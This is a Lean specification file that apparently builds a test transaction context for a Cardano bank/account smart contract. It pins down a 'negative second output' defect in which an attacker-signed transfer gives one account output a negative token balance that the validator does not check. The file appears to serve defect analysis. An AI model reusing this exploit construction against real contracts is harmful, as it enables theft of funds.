import CardanoLedgerApi.V3
import CardanoLedgerApi.V3.Contexts
import CardanoLedgerApi.V3.Tx
import CardanoLedgerApi.V2.Tx
import CardanoLedgerApi.V1.Address
import CardanoLedgerApi.V1.Credential
import CardanoLedgerApi.V1.Scripts
import CardanoLedgerApi.V1.Value
import CardanoLedgerApi.IsData.Class
import PlutusCore.UPLC.Term
import PlutusCore.Data
import PlutusCore.Integer
import PlutusCore.ByteString
import CabolBlaster.Spec

/-!
Deep pin for bank-10 transfer negative-second-output defect.

Structure-concrete: 1 bank in/out, 2 account ins/outs with ASCII policy
asset "A". Free leaves: negativeBal, bankLovelace.
PROCEDURE only checks counts + bank lovelace conservation; negative
second account balance is the exploit (unchecked).
-/

open CardanoLedgerApi.V3
open CardanoLedgerApi.V3.Contexts
open CardanoLedgerApi.V2.Tx
open CardanoLedgerApi.V1.Address
open CardanoLedgerApi.V1.Credential
open CardanoLedgerApi.V1.Scripts
open CardanoLedgerApi.V1.Value
open CardanoLedgerApi.IsData.Class
open PlutusCore.UPLC.Term
open PlutusCore.Data (Data)
open PlutusCore.Integer (Integer)
open PlutusCore.ByteString (ByteString)

def bank10PolicyAscii : ByteString :=
  { data := "60606060606060606060606060606060606060606060606060606060" }

def bank10TokenA : ByteString := { data := "A" }

def bank10AttackerPk : PubKeyHash :=
  { data := "\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA\xAA" }

def bank10BankInRef : CardanoLedgerApi.V3.TxOutRef :=
  { txOutRefId := { data := "\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01\x01" }
    txOutRefIdx := 0 }

def bank10AcctInRef0 : CardanoLedgerApi.V3.TxOutRef :=
  { txOutRefId := { data := "\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02" }
    txOutRefIdx := 0 }

def bank10AcctInRef1 : CardanoLedgerApi.V3.TxOutRef :=
  { txOutRefId := { data := "\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02\x02" }
    txOutRefIdx := 1 }

abbrev bank10AcctValue (lovelace qty : Integer) : Value :=
  [ (Data.B bank10PolicyAscii, Data.Map [(Data.B bank10TokenA, Data.I qty)]),
    (Data.B adaSymbol, Data.Map [(Data.B adaToken, Data.I lovelace)]) ]

abbrev bank10MkScriptOut (sh : ScriptHash) (value : Value) (datum : Data) : TxOut :=
  { txOutAddress :=
      { addressCredential := Credential.ScriptCredential sh
        addressStakingCredential := none }
    txOutValue := value
    txOutDatum := OutputDatum.OutputDatum datum
    txOutReferenceScript := none }

abbrev bank10MkScriptIn
    (ref : CardanoLedgerApi.V3.TxOutRef) (sh : ScriptHash) (value : Value) (datum : Data) :
    TxInInfo :=
  { txInInfoOutRef := ref
    txInInfoResolved := bank10MkScriptOut sh value datum }

/-- Transfer deep pin. Leaves: negativeBal, bankLovelace. -/
abbrev bank10DeepPinnedSpendingInputs
    (negativeBal bankLovelace : Integer)
    (base : ScriptContext) : List Term :=
  let bankInDatum : Data := Data.Constr 0 []
  let bankIn :=
    bank10MkScriptIn bank10BankInRef cabolScriptHash_bank_script
      (lovelaceValue bankLovelace) bankInDatum
  -- Two account inputs (token A qty 1 each).
  let acctIn0 :=
    bank10MkScriptIn bank10AcctInRef0 cabolScriptHash_account_script
      (bank10AcctValue (0 : Integer) 1) (Data.Constr 0 [Data.I 0])
  let acctIn1 :=
    bank10MkScriptIn bank10AcctInRef1 cabolScriptHash_account_script
      (bank10AcctValue (0 : Integer) 1) (Data.Constr 0 [Data.I 0])
  let out0 :=
    bank10MkScriptOut cabolScriptHash_bank_script
      (lovelaceValue bankLovelace) (Data.Constr 0 [])
  -- Inflated positive first account out; negative second (exploit).
  let out1 :=
    bank10MkScriptOut cabolScriptHash_account_script
      (bank10AcctValue (1000 : Integer) 1) (Data.Constr 0 [Data.I 1000])
  let out2 :=
    bank10MkScriptOut cabolScriptHash_account_script
      (bank10AcctValue negativeBal 1) (Data.Constr 0 [Data.I negativeBal])
  -- Redeemer: ATTACKER-PKH, NEGATIVE-BALANCE, BANK-LOVELACE.
  let redeemer : Data :=
    Data.Constr 0
      [Data.B bank10AttackerPk, Data.I negativeBal, Data.I bankLovelace]
  let info := base.scriptContextTxInfo
  let pinnedInfo : TxInfo :=
    { info with
      txInfoInputs := [bankIn, acctIn0, acctIn1]
      txInfoOutputs := [out0, out1, out2]
      txInfoReferenceInputs := []
      txInfoSignatories := [bank10AttackerPk]
      txInfoFee := (1 : Integer) }
  let pinnedCtx : ScriptContext :=
    { scriptContextTxInfo := pinnedInfo
      scriptContextRedeemer := redeemer
      scriptContextScriptInfo := ScriptInfo.SpendingScript bank10BankInRef (some bankInDatum) }
  [toTerm pinnedCtx]
